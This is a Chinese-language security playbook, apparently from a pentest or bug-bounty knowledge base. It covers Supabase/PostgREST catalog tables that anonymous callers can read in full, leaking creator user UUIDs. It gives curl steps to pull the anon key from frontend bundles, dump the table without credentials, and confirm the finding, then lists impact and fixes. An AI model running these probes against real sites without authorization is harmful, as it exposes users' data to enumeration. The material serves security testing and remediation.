# PostgREST 公共目录表匿名全表可读 + created_by 用户 UUID 泄露

## 0. 适用条件
- 目标前端为 Supabase 架构：bundle 内硬编码 `https://<ref>.supabase.co` 与 anon JWT（payload `role=anon`、含 `ref`）。
- 站内有「公共目录/字典表」给前端下拉框、标签选择器使用（tag catalog、categories、public options 一类），通常对 anon 整表 GRANT SELECT。
- 该表允许普通用户自建条目，并有 `created_by` / `owner_id` / `user_id` 创建者列。
- 前置只需前端公开的 anon publishable key：**不带任何 Authorization、不带 Cookie、无账号**。

## 1. 取 anon key 与项目地址（现取，key 随构建轮换，勿抄死值）
```bash
curl -sk https://<FRONTEND_HOST>/ | grep -oE 'assets/[^"]+\.js' | head -5
curl -sk https://<FRONTEND_HOST>/assets/<chunk>.js \
  | grep -oE 'https://[a-z0-9]+\.supabase\.co|eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9\.[A-Za-z0-9_.-]+' | sort -u
```
更省事：`GET https://<FRONTEND_HOST>/.well-known/oauth-protected-resource` 的 `authorization_servers` 直接给出 `<ref>.supabase.co/auth/v1`。

## 2. 主判据：仅带 apikey 的匿名全表读
```bash
curl -sS --noproxy '*' \
  -H "apikey: <ANON>" -H 'Accept: application/json' \
  "https://<REF>.supabase.co/rest/v1/offer_tag_catalog?select=id,key,name,category_id,active,created_by&limit=200" \
  -o tags.json -w '%{http_code} %{size_download}\n'
```
判定成立需要同时满足：
1. HTTP 200 且 body 是**非空 JSON 数组**（本实例 71 行 / 11266B）；
2. 存在用户自建行（key 形如 `custom_<hash>`、`system_claim=false`）；
3. 这些行的 `created_by` 是**非空的真实用户 UUID**（本实例 6/6 行、4 个不同 UUID）。

## 3. 排除误判（必做两发对照）
```bash
# 3a) 换任意已有普通账号的 access_token 打同一请求
curl -sS --noproxy '*' -H "apikey: <ANON>" -H "Authorization: Bearer <USER_AT>" \
  "https://<REF>.supabase.co/rest/v1/offer_tag_catalog?select=id,key,name,category_id,active,created_by&limit=200" \
  -o tags_user.json -w '%{http_code} %{size_download}\n'
cmp tags.json tags_user.json && echo "字节相同 => 全表公开，不是按登录态定域"
# 3b) 随机不存在的表名做阴性基线（应为 404 + code=PGRST205）
curl -sS --noproxy '*' -H "apikey: <ANON>" \
  "https://<REF>.supabase.co/rest/v1/zzqxnope_table?select=*&limit=1"
```

## 4. 写入侧旁证（可选，需自有普通账号）
对站点的「新建标签」ServerFn/RPC（hash 从客户端 chunk 现取，随构建轮换）提交一个探针名：
```
POST /_serverFn/<hash>        Host: <FRONTEND_HOST>
Authorization: Bearer <USER_AT>
x-tsr-serverFn: true
Content-Type: application/json
<seroval({"name":"probe<rand>tag"})>
```
若返回的新行 `{key:"custom_...", active:true, system_claim:false, created_by:"<当前用户UUID>"}`，且随后出现在第 2 步的**匿名**结果中，则 `created_by = 当前用户 UUID` 的映射被直证。注意：前端若有 anti-impersonation 命名正则与每单标签数量上限，属设计护栏，不据此升档。

## 5. 判据速查
| 响应 | 含义 |
|---|---|
| 200 + 非空数组 + `created_by` 非空 UUID | **成立**：匿名可读全表并枚举创建者用户 UUID |
| 200 + `[]` / `content-range: */0` | 不成立：RLS 已清空，只是表存在 |
| 200 + 数组但 `created_by` 全 null | 不成立：只是公共字典，无用户关联 |
| 401 `42501` permission denied for table | 不成立：anon 无 GRANT |
| 404 `PGRST205` | 表名不对（hint 会推荐最相近真实表名，可自动收敛） |
| 400 `42703` + hint | 列名不对，hint 直接给出正确列名 |

## 6. 常见失败原因
- 只带 `Authorization: Bearer <ANON>` 不带 `apikey`：部分部署回 `401 Invalid API key`；anon 基线应保持「仅 apikey」。
- 用登录用户 token 打第一发：RLS 结果与匿名不同，会把「全表公开」误判成「登录可见」，务必保留匿名基线。
- 表名猜错：先用 42703 列名 hint + PGRST205 表名 hint 收敛（同源打法见「Supabase/PostgREST 零凭据 schema 测绘」，kb#829）。
- 走本机/平台 mitm 代理：supabase.co 请求会被改写或 TLS 中断，出现 000/非 JSON；一律 `--noproxy '*'`。
- 把 `200 []` 当命中：必须看 body 是否非空、`content-range` 是否 `*/0`。

## 7. 影响与边界
- 实际获得：匿名零成本读取全量标签目录（含未在 UI 展示的条目）+ 枚举「用过自定义标签功能的真实用户 UUID」及其标签名。
- 不含邮箱/昵称/手机号，不能直接接管账号或获卡；单条定 **low**。
- 放大方向：若后台/客服系统按 UUID 反查用户，可把 UUID 集合变成可读用户档案的入口；也可与其它匿名可读表做 UUID 关联。
- 同类面排查：`select=*` 扫所有「公共目录/字典/选项」表，重点看 `created_by`、`owner_id`、`user_id`、`updated_by` 列；这类表最容易被当成「反正要公开」而漏配 RLS。

## 8. 修复
1. 对 anon 撤销 `offer_tag_catalog` 的 SELECT，改为只暴露系统标签的视图/RLS 策略（如 `active=true AND system_claim=true`），完全不投影 `created_by`。
2. 公共字典与用户数据分表：目录表只放 `id/key/name/category_id/active`，创建者关系放私有表。
3. PostgREST 侧对 anon 只 GRANT 必要列，禁止 `select=*` 级整表授权。